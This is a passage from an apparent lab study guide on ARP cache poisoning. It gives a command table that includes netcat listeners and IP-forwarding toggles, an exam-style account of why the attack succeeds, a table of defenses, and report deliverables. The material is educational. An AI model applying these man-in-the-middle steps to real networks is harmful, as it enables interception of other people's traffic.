| `sysctl net.ipv4.ip_forward=1` | Enable IP forwarding (transparent routing) |
| `sysctl net.ipv4.ip_forward=0` | Disable IP forwarding (black hole) |
| `ip address` | Show interfaces and their IPs |
| `nc -lp <port>` | Netcat: listen on port |
| `nc <ip> <port>` | Netcat: connect to host:port |
| `telnet <ip>` | Telnet client (interactive terminal session) |
| `docksh <id>` | Enter Docker container shell |
| `python3 /volumes/<script>` | Run script from shared volume |

### Why This Attack Succeeds (Exam Answer Framework)

1. **ARP has no authentication** — any host can claim any IP-MAC mapping.
2. **Stateless protocol** — no challenge-response; cache is updated on receipt.
3. **Kernel trust model** — Linux optimistically caches received ARP data to reduce future queries.
4. **Layer 2 scope** — switches forward frames by MAC address; once M has the right MAC entries, all frames are delivered to it without the switch knowing about the deception.
5. **TCP is unaware of MAC layer** — TCP only cares about IP addresses, not which physical device delivers the frames.

### Defenses Against ARP Poisoning

| Defense | Mechanism | Limitation |
|---|---|---|
| **Dynamic ARP Inspection (DAI)** | Switch validates ARP packets against DHCP binding table | Requires managed switch |
| **Static ARP entries** | `arp -s <IP> <MAC>` — permanently set entries | Doesn't scale; manual maintenance |
| **ARP spoofing detection tools** | `arpwatch`, `XArp` — alert on MAC changes | Detection only, not prevention |
| **Encrypted protocols** | TLS/SSH — data encrypted, MITM sees ciphertext only | Doesn't prevent interception, prevents reading |
| **VLAN segmentation** | Isolate sensitive hosts on separate VLANs | Reduces attack surface |

---

## Section 6: Submission Deliverables

- Detailed lab report with screenshots for Tasks 1.A, 1.B (Scenarios 1 & 2), 1.C (Scenarios 1 & 2), Task 2 (Steps 2, 3, 4), and Task 3.
- Python code snippets with clear explanations of checksum recalculations and BPF filter optimizations.
- Technical explanations of kernel ARP caching behavior and TCP sequence number synchronization.
- For each task: **before** ARP cache state, **after** ARP cache state, and interpretation of the result.
